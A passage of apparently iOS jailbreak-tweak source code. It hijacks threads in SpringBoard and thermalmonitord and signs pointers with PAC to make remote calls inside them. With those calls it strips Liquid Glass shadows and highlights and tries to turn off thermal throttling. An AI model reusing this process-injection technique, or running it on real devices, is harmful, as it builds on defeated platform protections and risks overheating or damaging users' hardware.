                pending, pendingActive, disableIconFlyIn, fullGlass, progress,
                logger, error)) return NO;
    }
    if (options->enableControlCenterAnimations) {
        RCDuoApplyControlCenterAnimations(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, logger);
    }
    BOOL removeRing = options->removeRingShadow && !fullGlass;
    BOOL removeHighlights = options->removeHighlights && !fullGlass;
    if (!removeRing && !removeHighlights && !fullGlass) {
        if (progress) progress(3);
        return YES;
    }

    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "_setjmp");
    if (!objcMsgSend || !mallocFn || !setjmpFn) {
        if (error) *error = RCError(221,
            @"glass cleanup remote call targets were unavailable");
        return NO;
    }

    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t arrayClass = RCDuoClass(signer, "NSArray");
    uint64_t mutableArrayClass = RCDuoClass(signer, "NSMutableArray");
    uint64_t predicateClass = RCDuoClass(signer, "NSPredicate");
    uint64_t numberClass = RCDuoClass(signer, "NSNumber");
    uint64_t decimalClass = RCDuoClass(signer, "NSDecimalNumber");
    uint64_t applicationClass = RCDuoClass(signer, "UIApplication");
    if (!stringClass || !arrayClass || !mutableArrayClass ||
        !predicateClass || !numberClass || !decimalClass ||
        !applicationClass) {
        if (error) *error = RCError(222,
            @"glass cleanup Foundation or UIKit classes were unavailable");
        return NO;
    }
    uint64_t casdfLayerClass = RCDuoClass(signer, "CASDFLayer");
    uint64_t keyFillClass = RCDuoClass(
        signer, "CASDFKeyFillHighlightEffect");
    uint64_t glassHighlightClass = RCDuoClass(
        signer, "CASDFGlassHighlightEffect");
    uint64_t shadowEffectClass = RCDuoClass(signer, "CASDFShadowEffect");

    static const char *const filterKeys[] = {
        "inputRingShadowMask",
        "inputRingShadowOpacity",
        "inputRingShadowStrokeWidth",
        "inputRingShadowOffset",
        "inputRingShadowBlurRadius",
        "inputShadowOpacity",
        "inputSDRShadowOpacity",
        "inputKeyFillHighlightAmount",
    };
    static const char *const effectKeys[] = {
        "keyAmount",
        "fillAmount",
        "amount",
    };
    char blob[0x600] = {0};
    size_t blobLen = 0;
    size_t filterKeyOffsets[sizeof(filterKeys) / sizeof(filterKeys[0])] = {0};
    size_t effectKeyOffsets[sizeof(effectKeys) / sizeof(effectKeys[0])] = {0};
    size_t offGlassName = 0, offGlassFormat = 0, offClassFormat = 0;
    size_t offSublayerUnionKey = 0;
    size_t offDecimal006 = 0, offDecimal01333 = 0, offDecimal04 = 0;
#define RC_GLASS_APPEND(offsetVar, value) do { size_t _len = strlen(value) + 1; if (blobLen + _len > sizeof(blob)) { if (error) *error = RCError(223, @"glass cleanup string table overflow"); return NO; } (offsetVar) = blobLen; memcpy(blob + blobLen, (value), _len); blobLen += _len; } while (0)
    for (size_t index = 0;
         index < sizeof(filterKeys) / sizeof(filterKeys[0]); ++index) {
        RC_GLASS_APPEND(filterKeyOffsets[index], filterKeys[index]);
    }
    for (size_t index = 0;
         index < sizeof(effectKeys) / sizeof(effectKeys[0]); ++index) {
        RC_GLASS_APPEND(effectKeyOffsets[index], effectKeys[index]);
    }
    RC_GLASS_APPEND(offGlassName, "glassBackground");
    RC_GLASS_APPEND(offGlassFormat, "ANY filters.name == 'glassBackground'");
    RC_GLASS_APPEND(offClassFormat, "class == %@");
    RC_GLASS_APPEND(offSublayerUnionKey, "@unionOfArrays.sublayers");
    RC_GLASS_APPEND(offDecimal006, "0.06");
    RC_GLASS_APPEND(offDecimal01333, "0.1333333");
    RC_GLASS_APPEND(offDecimal04, "0.4");
#undef RC_GLASS_APPEND

    uint64_t mallocArgs[1] = {sizeof(blob)};
    uint64_t result = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, mallocFn, mallocArgs, 1, NULL, 0,
            &result, logger, error, @"glass-malloc")) return NO;
    uint64_t buffer = result;
    if (!buffer) {
        if (error) *error = RCError(224,
            @"glass cleanup target buffer allocation failed");
        return NO;
    }
    if (!RCDuoWriteTargetBytes(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setjmpFn, buffer, blob, blobLen, logger,
            error, @"glass-spill")) return NO;
    if (progress) progress(1);

#define RC_GLASS_MSG(receiver_, selector_, count_, a1_, a2_, a3_, a4_, out_) RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, objcMsgSend, (receiver_), (selector_), (count_), (a1_), (a2_), (a3_), (a4_), (out_), logger, error)
    uint64_t filterKeyObjects[sizeof(filterKeys) / sizeof(filterKeys[0])] = {0};
    uint64_t effectKeyObjects[sizeof(effectKeys) / sizeof(effectKeys[0])] = {0};
    for (size_t index = 0;
         index < sizeof(filterKeys) / sizeof(filterKeys[0]); ++index) {
        if (!RC_GLASS_MSG(stringClass, "stringWithUTF8String:", 1,
                          buffer + filterKeyOffsets[index], 0, 0, 0,
                          &filterKeyObjects[index]) ||
            !filterKeyObjects[index]) {
            if (error && !*error) *error = RCError(225,
                @"glass cleanup filter key string creation failed");
            return NO;
        }
    }
    for (size_t index = 0;
         index < sizeof(effectKeys) / sizeof(effectKeys[0]); ++index) {
        if (!RC_GLASS_MSG(stringClass, "stringWithUTF8String:", 1,
                          buffer + effectKeyOffsets[index], 0, 0, 0,
                          &effectKeyObjects[index]) ||
            !effectKeyObjects[index]) {
            if (error && !*error) *error = RCError(225,
                @"glass cleanup effect key string creation failed");
            return NO;
        }
    }
    uint64_t glassName = 0, glassFormat = 0, classFormat = 0;
    uint64_t numberZero = 0;
    if (!RC_GLASS_MSG(stringClass, "stringWithUTF8String:", 1,
                      buffer + offGlassName, 0, 0, 0, &glassName) ||
        !glassName ||
        !RC_GLASS_MSG(stringClass, "stringWithUTF8String:", 1,
                      buffer + offGlassFormat, 0, 0, 0, &glassFormat) ||
        !glassFormat ||
        !RC_GLASS_MSG(stringClass, "stringWithUTF8String:", 1,
                      buffer + offClassFormat, 0, 0, 0, &classFormat) ||
        !classFormat ||
        !RC_GLASS_MSG(numberClass, "numberWithInteger:", 1, 0, 0, 0, 0,
                      &numberZero) || !numberZero) {
        if (error && !*error) *error = RCError(225,
            @"glass cleanup filter name or predicate strings were unavailable");
        return NO;
    }
    uint64_t numberOne = 0, numberFour = 0, numberEight = 0, numberFive = 0;
    uint64_t decimal006 = 0, decimal01333 = 0, decimal04 = 0;
    uint64_t decimalString = 0;
    if (!RC_GLASS_MSG(numberClass, "numberWithInteger:", 1, 1, 0, 0, 0,
                      &numberOne) || !numberOne ||
        !RC_GLASS_MSG(numberClass, "numberWithInteger:", 1, 4, 0, 0, 0,
                      &numberFour) || !numberFour ||
        !RC_GLASS_MSG(numberClass, "numberWithInteger:", 1, 8, 0, 0, 0,
                      &numberEight) || !numberEight ||
        !RC_GLASS_MSG(numberClass, "numberWithInteger:", 1, 5, 0, 0, 0,
                      &numberFive) || !numberFive) {
        if (error && !*error) *error = RCError(225,
            @"glass preset integer numbers were unavailable");
        return NO;
    }
    if (!RC_GLASS_MSG(stringClass, "stringWithUTF8String:", 1,
                      buffer + offDecimal006, 0, 0, 0, &decimalString) ||
        !decimalString ||
        !RC_GLASS_MSG(decimalClass, "decimalNumberWithString:", 1,
                      decimalString, 0, 0, 0, &decimal006) || !decimal006) {
        if (error && !*error) *error = RCError(225,
            @"glass preset decimal number creation failed");
        return NO;
    }
    if (!RC_GLASS_MSG(stringClass, "stringWithUTF8String:", 1,
                      buffer + offDecimal01333, 0, 0, 0, &decimalString) ||
        !decimalString ||
        !RC_GLASS_MSG(decimalClass, "decimalNumberWithString:", 1,
                      decimalString, 0, 0, 0, &decimal01333) ||
        !decimal01333) {
        if (error && !*error) *error = RCError(225,
            @"glass preset decimal number creation failed");
        return NO;
    }
    if (!RC_GLASS_MSG(stringClass, "stringWithUTF8String:", 1,
                      buffer + offDecimal04, 0, 0, 0, &decimalString) ||
        !decimalString ||
        !RC_GLASS_MSG(decimalClass, "decimalNumberWithString:", 1,
                      decimalString, 0, 0, 0, &decimal04) || !decimal04) {
        if (error && !*error) *error = RCError(225,
            @"glass preset decimal number creation failed");
        return NO;
    }
    uint64_t regularValues[8] = {
        numberOne, decimal006, numberFour, numberEight,
        numberFive, decimal01333, numberZero, decimal04,
    };
    uint64_t sublayerUnionKey = 0;
    if (!RC_GLASS_MSG(stringClass, "stringWithUTF8String:", 1,
                      buffer + offSublayerUnionKey, 0, 0, 0,
                      &sublayerUnionKey) || !sublayerUnionKey) {
        if (error && !*error) *error = RCError(225,
            @"glass cleanup sublayer key string creation failed");
        return NO;
    }

    uint64_t glassPredicate = 0;
    if (!RC_GLASS_MSG(predicateClass, "predicateWithFormat:", 1,
                      glassFormat, 0, 0, 0, &glassPredicate) ||
        !glassPredicate) {
        if (error && !*error) *error = RCError(226,
            @"glass cleanup glassBackground predicate creation failed");
        return NO;
    }
    uint64_t casdfPredicate = 0;
    if (casdfLayerClass) {
        uint64_t classArray = 0;
        if (!RC_GLASS_MSG(arrayClass, "arrayWithObject:", 1, casdfLayerClass,
                          0, 0, 0, &classArray) || !classArray ||
            !RC_GLASS_MSG(predicateClass,
                          "predicateWithFormat:argumentArray:", 2, classFormat,
                          classArray, 0, 0, &casdfPredicate) || !casdfPredicate) {
            if (error && !*error) *error = RCError(226,
                @"glass cleanup CASDFLayer predicate creation failed");
            return NO;
        }
    }

    uint64_t app = 0;
    if (!RC_GLASS_MSG(applicationClass, "sharedApplication", 0, 0, 0, 0, 0,
                      &app) || !app) {
        if (error && !*error) *error = RCError(227,
            @"UIApplication.sharedApplication was nil in SpringBoard");
        return NO;
    }
    uint64_t windows = 0;
    if (!RC_GLASS_MSG(app, "windows", 0, 0, 0, 0, 0, &windows) || !windows) {
        if (error && !*error) *error = RCError(227,
            @"SpringBoard returned no UIApplication windows");
        return NO;
    }
    uint64_t windowCount = 0;
    if (!RC_GLASS_MSG(windows, "count", 0, 0, 0, 0, 0, &windowCount) ||
        !windowCount) {
        if (error && !*error) *error = RCError(227,
            @"SpringBoard returned an empty window list");
        return NO;
    }
    uint64_t allLayers = 0;
    uint64_t frontierLayers = 0;
    if (!RC_GLASS_MSG(mutableArrayClass, "array", 0, 0, 0, 0, 0,
                      &allLayers) || !allLayers ||
        !RC_GLASS_MSG(mutableArrayClass, "array", 0, 0, 0, 0, 0,
                      &frontierLayers) || !frontierLayers) {
        if (error && !*error) *error = RCError(227,
            @"glass cleanup layer array creation failed");
        return NO;
    }

    unsigned scannedWindows = 0;
    unsigned layerRoots = 0;
    for (uint64_t windowIndex = 0; windowIndex < windowCount; ++windowIndex) {
        uint64_t window = 0;
        if (!RC_GLASS_MSG(windows, "objectAtIndex:", 1, windowIndex, 0, 0, 0,
                          &window) || !window) {
            if (error && !*error) *error = RCError(227,
                @"glass cleanup window enumeration failed");
            return NO;
        }
        uint64_t windowLayer = 0;
        if (!RC_GLASS_MSG(window, "layer", 0, 0, 0, 0, 0,
                          &windowLayer)) return NO;
        if (!windowLayer) continue;
        if (!RC_GLASS_MSG(allLayers, "addObject:", 1, windowLayer, 0, 0, 0,
                          NULL) ||
            !RC_GLASS_MSG(frontierLayers, "addObject:", 1, windowLayer,
                          0, 0, 0, NULL)) return NO;
        ++scannedWindows;
        ++layerRoots;
    }
    if (!layerRoots) {
        if (error) *error = RCError(228,
            @"no SpringBoard window exposed a layer");
        return NO;
    }

    unsigned depth = 0;
    const unsigned maxDepth = 64;
    while (depth < maxDepth) {
        uint64_t frontierCount = 0;
        if (!RC_GLASS_MSG(frontierLayers, "count", 0, 0, 0, 0, 0,
                          &frontierCount)) return NO;
        if (!frontierCount) break;
        uint64_t nextLayers = 0;
        if (!RC_GLASS_MSG(frontierLayers, "valueForKeyPath:", 1,
                          sublayerUnionKey, 0, 0, 0,
                          &nextLayers)) return NO;
        if (!nextLayers) break;
        uint64_t nextCount = 0;
        if (!RC_GLASS_MSG(nextLayers, "count", 0, 0, 0, 0, 0,
                          &nextCount)) return NO;
        if (!nextCount) break;
        if (!RC_GLASS_MSG(allLayers, "addObjectsFromArray:", 1,
                          nextLayers, 0, 0, 0, NULL)) return NO;
        frontierLayers = nextLayers;
        ++depth;
    }

    uint64_t layerCount = 0;
    if (!RC_GLASS_MSG(allLayers, "count", 0, 0, 0, 0, 0, &layerCount) ||
        !layerCount) {
        if (error && !*error) *error = RCError(228,
            @"SpringBoard returned no view layers");
        return NO;
    }
    RCLog(logger,
        @"RC DUO GLASS SCAN windows=%u roots=%u layers=%llu depth=%u",
        scannedWindows, layerRoots, layerCount, depth);

    uint64_t glassLayers = 0;
    if (!RC_GLASS_MSG(allLayers, "filteredArrayUsingPredicate:", 1,
                      glassPredicate, 0, 0, 0, &glassLayers) ||
        !glassLayers) {
        if (error && !*error) *error = RCError(228,
            @"glassBackground layer lookup failed");
        return NO;
    }
    uint64_t glassLayerCount = 0;
    if (!RC_GLASS_MSG(glassLayers, "count", 0, 0, 0, 0, 0,
                      &glassLayerCount)) return NO;

    uint64_t casdfLayers = 0, casdfLayerCount = 0;
    if (casdfPredicate) {
        if (!RC_GLASS_MSG(allLayers, "filteredArrayUsingPredicate:", 1,
                          casdfPredicate, 0, 0, 0, &casdfLayers) ||
            !casdfLayers) {
            if (error && !*error) *error = RCError(228,
                @"CASDFLayer lookup failed");
            return NO;
        }
        if (!RC_GLASS_MSG(casdfLayers, "count", 0, 0, 0, 0, 0,
                          &casdfLayerCount)) return NO;
    }

    unsigned touchedLayers = 0, replacedFilters = 0;
    for (uint64_t layerIndex = 0; layerIndex < glassLayerCount;
         ++layerIndex) {
        uint64_t layer = 0;
        if (!RC_GLASS_MSG(glassLayers, "objectAtIndex:", 1, layerIndex, 0, 0,
                          0, &layer)) return NO;
        if (!layer) continue;
        uint64_t filters = 0;
        if (!RC_GLASS_MSG(layer, "filters", 0, 0, 0, 0, 0,
                          &filters)) return NO;
        if (!filters) continue;
        uint64_t filterCount = 0;
        if (!RC_GLASS_MSG(filters, "count", 0, 0, 0, 0, 0,
                          &filterCount)) return NO;
        if (!filterCount) continue;
        uint64_t mutableFilters = 0;
        if (!RC_GLASS_MSG(filters, "mutableCopy", 0, 0, 0, 0, 0,
                          &mutableFilters)) return NO;
        if (!mutableFilters) continue;
        BOOL changed = NO;
        for (uint64_t filterIndex = 0; filterIndex < filterCount;
             ++filterIndex) {
            uint64_t filter = 0;
            if (!RC_GLASS_MSG(filters, "objectAtIndex:", 1, filterIndex, 0, 0,
                              0, &filter)) return NO;
            if (!filter) continue;
            uint64_t filterName = 0;
            if (!RC_GLASS_MSG(filter, "name", 0, 0, 0, 0, 0,
                              &filterName)) return NO;
            if (!filterName) continue;
            uint64_t equalName = 0;
            if (!RC_GLASS_MSG(filterName, "isEqualToString:", 1, glassName, 0,
                              0, 0, &equalName)) return NO;
            if (!(equalName & 0xff)) continue;
            uint64_t filterCopy = 0;
            if (!RC_GLASS_MSG(filter, "mutableCopy", 0, 0, 0, 0, 0,
                              &filterCopy)) return NO;
            if (!filterCopy) {
                if (error && !*error) *error = RCError(229,
                    @"glassBackground filter copy failed");
                return NO;
            }
            for (unsigned keyIndex = 0;
                 keyIndex < sizeof(filterKeys) / sizeof(filterKeys[0]);
                 ++keyIndex) {
                BOOL shouldSet = fullGlass ? YES :
                    (keyIndex < 7 ? removeRing : removeHighlights);
                if (!shouldSet) continue;
                uint64_t filterValue = fullGlass ?
                    regularValues[keyIndex] : numberZero;
                if (!RC_GLASS_MSG(filterCopy, "setValue:forKey:", 2,
                                  filterValue, filterKeyObjects[keyIndex], 0, 0,
                                  NULL)) return NO;
            }
            if (!RC_GLASS_MSG(mutableFilters,
                              "replaceObjectAtIndex:withObject:", 2,
                              filterIndex, filterCopy, 0, 0, NULL)) return NO;
            changed = YES;
            ++replacedFilters;
        }
        if (changed) {
            if (!RC_GLASS_MSG(layer, "setFilters:", 1, mutableFilters,
                              0, 0, 0, NULL)) return NO;
            ++touchedLayers;
        }
    }
    if (progress) progress(2);

    unsigned scannedCasdf = 0, keyFillLayers = 0, glassHighlightLayers = 0;
    unsigned shadowLayers = 0;
    uint64_t highlightValue = fullGlass ? numberOne : numberZero;
    for (uint64_t layerIndex = 0; layerIndex < casdfLayerCount;
         ++layerIndex) {
        uint64_t layer = 0;
        if (!RC_GLASS_MSG(casdfLayers, "objectAtIndex:", 1, layerIndex, 0, 0,
                          0, &layer)) return NO;
        if (!layer) continue;
        uint64_t effect = 0;
        if (!RC_GLASS_MSG(layer, "effect", 0, 0, 0, 0, 0,
                          &effect)) return NO;
        if (!effect) continue;
        ++scannedCasdf;

        if ((removeHighlights || fullGlass) && keyFillClass) {
            uint64_t isKeyFill = 0;
            if (!RC_GLASS_MSG(effect, "isKindOfClass:", 1, keyFillClass, 0, 0,
                              0, &isKeyFill)) return NO;
            if (isKeyFill & 0xff) {
                uint64_t copiedEffect = 0;
                if (!RC_GLASS_MSG(effect, "copy", 0, 0, 0, 0, 0,
                                  &copiedEffect)) return NO;
                if (!copiedEffect) {
                    if (error && !*error) *error = RCError(230,
                        @"CASDFKeyFillHighlightEffect copy failed");
                    return NO;
                }
                if (!RC_GLASS_MSG(copiedEffect, "setValue:forKey:", 2,
                                  highlightValue, effectKeyObjects[0], 0, 0,
                                  NULL) ||
                    !RC_GLASS_MSG(copiedEffect, "setValue:forKey:", 2,
                                  highlightValue, effectKeyObjects[1], 0, 0,
                                  NULL) ||
                    !RC_GLASS_MSG(layer, "setEffect:", 1, copiedEffect, 0, 0,
                                  0, NULL)) return NO;
                ++keyFillLayers;
                continue;
            }
        }
        if ((removeHighlights || fullGlass) && glassHighlightClass) {
            uint64_t isGlassHighlight = 0;
            if (!RC_GLASS_MSG(effect, "isKindOfClass:", 1, glassHighlightClass,
                              0, 0, 0, &isGlassHighlight)) return NO;
            if (isGlassHighlight & 0xff) {
                uint64_t copiedEffect = 0;
                if (!RC_GLASS_MSG(effect, "copy", 0, 0, 0, 0, 0,
                                  &copiedEffect)) return NO;
                if (!copiedEffect) {
                    if (error && !*error) *error = RCError(230,
                        @"CASDFGlassHighlightEffect copy failed");
                    return NO;
                }
                if (!RC_GLASS_MSG(copiedEffect, "setValue:forKey:", 2,
                                  highlightValue, effectKeyObjects[2], 0, 0,
                                  NULL) ||
                    !RC_GLASS_MSG(layer, "setEffect:", 1, copiedEffect, 0, 0,
                                  0, NULL)) return NO;
                ++glassHighlightLayers;
                continue;
            }
        }
        if (removeRing && shadowEffectClass) {
            uint64_t isShadow = 0;
            if (!RC_GLASS_MSG(effect, "isKindOfClass:", 1, shadowEffectClass,
                              0, 0, 0, &isShadow)) return NO;
            if (isShadow & 0xff) {
                if (!RC_GLASS_MSG(layer, "setEffect:", 1, 0, 0, 0, 0,
                                  NULL)) return NO;
                ++shadowLayers;
            }
        }
    }

    if (!replacedFilters && !keyFillLayers && !glassHighlightLayers &&
        !shadowLayers && !fullGlass) {
        if (error && !*error) *error = RCError(231,
            [NSString stringWithFormat:
                @"no Liquid Glass shadow or highlight passes were available in SpringBoard (windows=%u layers=%llu glass=%llu casdf=%llu)",
                scannedWindows, layerCount, glassLayerCount, casdfLayerCount]);
        return NO;
    }
    RCLog(logger,
        @"RC DUO GLASS PASS windows=%u view_layers=%llu glass_layers=%llu glass_filters=%u touched_layers=%u casdf_layers=%llu casdf_scanned=%u keyfill=%u glass_highlight=%u shadow=%u ring=%d highlights=%d full_glass=%d",
        scannedWindows, layerCount, glassLayerCount, replacedFilters,
        touchedLayers, casdfLayerCount, scannedCasdf, keyFillLayers,
        glassHighlightLayers, shadowLayers, removeRing ? 1 : 0,
        removeHighlights ? 1 : 0, fullGlass ? 1 : 0);
    if (progress) progress(3);
#undef RC_GLASS_MSG
    return YES;
}

static BOOL RCDuoApplyThermalControl(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    const RCDuoThermalOptions *options, void (^progress)(NSInteger),
    krw_log_block_t logger, NSError **error) {
    if (!options->disableThermalThrottling) {
        RCLog(logger, @"RC DUO THERMAL skipped disable=0");
        return YES;
    }
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_msgSend");
    uint64_t objcGetClass = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_getClass");
    uint64_t selRegisterName = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "sel_registerName");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "_setjmp");
    if (!objcMsgSend || !objcGetClass || !selRegisterName ||
        !mallocFn || !setjmpFn) {
        if (error) *error = RCError(250,
            @"thermal remote call targets were unavailable");
        return NO;
    }

    enum {
        kThermalClassOffset = 0,
        kThermalSharedOffset = 16,
        kThermalCommonOffset = 32,
        kThermalDefaultOffset = 48,
        kThermalPutOffset = 64,
        kThermalNSStringOffset = 104,
        kThermalStringOffset = 120,
        kThermalNominalOffset = 144,
        kThermalRespondsOffset = 152,
        kThermalSimulationOffset = 176,
        kThermalCPMSHelperOffset = 208,
        kThermalTGraphSamplerOffset = 224,
        kThermalProductObjOffset = 240,
        kThermalValueForKeyOffset = 256,
        kThermalBufferSize = 320,
    };
    uint8_t bytes[kThermalBufferSize] = {0};
    memcpy(bytes + kThermalClassOffset, "CommonProduct", 14);
    memcpy(bytes + kThermalSharedOffset, "sharedInstance", 15);
    memcpy(bytes + kThermalCommonOffset, "commonProduct", 14);
    memcpy(bytes + kThermalDefaultOffset, "defaultProduct", 15);
    memcpy(bytes + kThermalPutOffset,
           "putDeviceInThermalSimulationMode:", 34);
    memcpy(bytes + kThermalNSStringOffset, "NSString", 9);
    memcpy(bytes + kThermalStringOffset, "stringWithUTF8String:", 21);
    memcpy(bytes + kThermalNominalOffset, "nominal", 8);
    memcpy(bytes + kThermalRespondsOffset, "respondsToSelector:", 20);
    memcpy(bytes + kThermalSimulationOffset,
           "isThermalSimulationModeEnabled", 31);
    memcpy(bytes + kThermalCPMSHelperOffset, "CPMSHelper", 11);
    memcpy(bytes + kThermalTGraphSamplerOffset, "TGraphSampler", 14);
    memcpy(bytes + kThermalProductObjOffset, "productObj", 11);
    memcpy(bytes + kThermalValueForKeyOffset, "valueForKey:", 12);

    uint64_t buffer = 0;
    uint64_t mallocArgs[1] = { kThermalBufferSize };
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, mallocFn, mallocArgs, 1, NULL, 0,
            &buffer, logger, error, @"thermal-buffer") || !buffer) {
        return NO;
    }
    if (!RCDuoWriteTargetBytes(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setjmpFn, buffer, bytes,
            sizeof(bytes), logger, error, @"thermal-strings")) {
        return NO;
    }

    uint64_t productClass = 0;
    uint64_t classArgs[1] = { buffer + kThermalClassOffset };
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcGetClass, classArgs, 1, NULL, 0,
            &productClass, logger, error, @"thermal-class") ||
        !productClass) {
        RCLog(logger, @"RC DUO THERMAL FAIL class=0");
        if (error && !*error) *error = RCError(251,
            @"thermalmonitord did not expose CommonProduct");
        return NO;
    }

    uint64_t selectorShared = 0, selectorCommon = 0, selectorDefault = 0;
    uint64_t selectorPut = 0, selectorNSString = 0, selectorString = 0;
    uint64_t selectorResponds = 0, selectorSimulation = 0;
    uint64_t selectorArgs[1];
    selectorArgs[0] = buffer + kThermalSharedOffset;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, selRegisterName, selectorArgs, 1,
            NULL, 0, &selectorShared, logger, error,
            @"thermal-sel-shared")) return NO;
    selectorArgs[0] = buffer + kThermalCommonOffset;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, selRegisterName, selectorArgs, 1,
            NULL, 0, &selectorCommon, logger, error,
            @"thermal-sel-common")) return NO;
    selectorArgs[0] = buffer + kThermalDefaultOffset;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, selRegisterName, selectorArgs, 1,
            NULL, 0, &selectorDefault, logger, error,
            @"thermal-sel-default")) return NO;
    selectorArgs[0] = buffer + kThermalPutOffset;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, selRegisterName, selectorArgs, 1,
            NULL, 0, &selectorPut, logger, error,
            @"thermal-sel-put")) return NO;
    selectorArgs[0] = buffer + kThermalNSStringOffset;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcGetClass, selectorArgs, 1,
            NULL, 0, &selectorNSString, logger, error,
            @"thermal-class-nsstring") || !selectorNSString) return NO;
    selectorArgs[0] = buffer + kThermalStringOffset;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, selRegisterName, selectorArgs, 1,
            NULL, 0, &selectorString, logger, error,
            @"thermal-sel-string")) return NO;
    selectorArgs[0] = buffer + kThermalRespondsOffset;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, selRegisterName, selectorArgs, 1,
            NULL, 0, &selectorResponds, logger, error,
            @"thermal-sel-responds")) return NO;
    selectorArgs[0] = buffer + kThermalSimulationOffset;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, selRegisterName, selectorArgs, 1,
            NULL, 0, &selectorSimulation, logger, error,
            @"thermal-sel-simulation")) return NO;
    uint64_t selectorValueForKey = 0;
    selectorArgs[0] = buffer + kThermalValueForKeyOffset;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, selRegisterName, selectorArgs, 1,
            NULL, 0, &selectorValueForKey, logger, error,
            @"thermal-sel-valueforkey")) return NO;

    uint64_t product = 0;
    uint64_t productObjString = 0;
    uint64_t productStringArgs[3] = {
        selectorNSString, selectorString, buffer + kThermalProductObjOffset };
    if (RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, productStringArgs, 3, NULL, 0,
            &productObjString, logger, NULL, @"thermal-product-string") &&
        productObjString) {
        for (unsigned helperIndex = 0;
             helperIndex < 2 && !product; helperIndex++) {
            uint64_t helperClass = 0;
            uint64_t helperClassArgs[1] = {
                buffer + (helperIndex == 0
                    ? kThermalCPMSHelperOffset
                    : kThermalTGraphSamplerOffset) };
            if (!RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcGetClass,
                    helperClassArgs, 1, NULL, 0, &helperClass, logger, NULL,
                    @"thermal-helper-class") || !helperClass) {
                continue;
            }
            uint64_t helperResponds = 0;
            uint64_t helperRespondsArgs[3] = {
                helperClass, selectorResponds, selectorShared };
            if (!RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    helperRespondsArgs, 3, NULL, 0, &helperResponds, logger,
                    NULL, @"thermal-helper-responds") ||
                !(helperResponds & 0xff)) {
                continue;
            }
            uint64_t helper = 0;
            uint64_t helperArgs[2] = { helperClass, selectorShared };
            if (!RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    helperArgs, 2, NULL, 0, &helper, logger, NULL,
                    @"thermal-helper-shared") || !helper) {
                continue;
            }
            uint64_t valueArgs[3] = {
                helper, selectorValueForKey, productObjString };
            uint64_t helperProduct = 0;
            if (!RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    valueArgs, 3, NULL, 0, &helperProduct, logger, NULL,
                    @"thermal-helper-product") || !helperProduct) {
                continue;
            }
            product = helperProduct;
            RCLog(logger,
                @"RC DUO THERMAL helper=%s product=0x%016llx",
                helperIndex == 0 ? "CPMSHelper" : "TGraphSampler",
                product);
        }
    }
    if (!product) {
    uint64_t sharedArgs[3] = { productClass, selectorResponds, selectorShared };
    uint64_t responds = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, sharedArgs, 3, NULL, 0,
            &responds, logger, error, @"thermal-responds-shared")) return NO;
    if (responds & 0xff) {
        uint64_t messageArgs[2] = { productClass, selectorShared };
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcMsgSend, messageArgs, 2,
                NULL, 0, &product, logger, error,
                @"thermal-shared")) return NO;
    }
    if (!product) {
        uint64_t commonArgs[3] = {
            productClass, selectorResponds, selectorCommon };
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcMsgSend, commonArgs, 3, NULL, 0,
                &responds, logger, error,
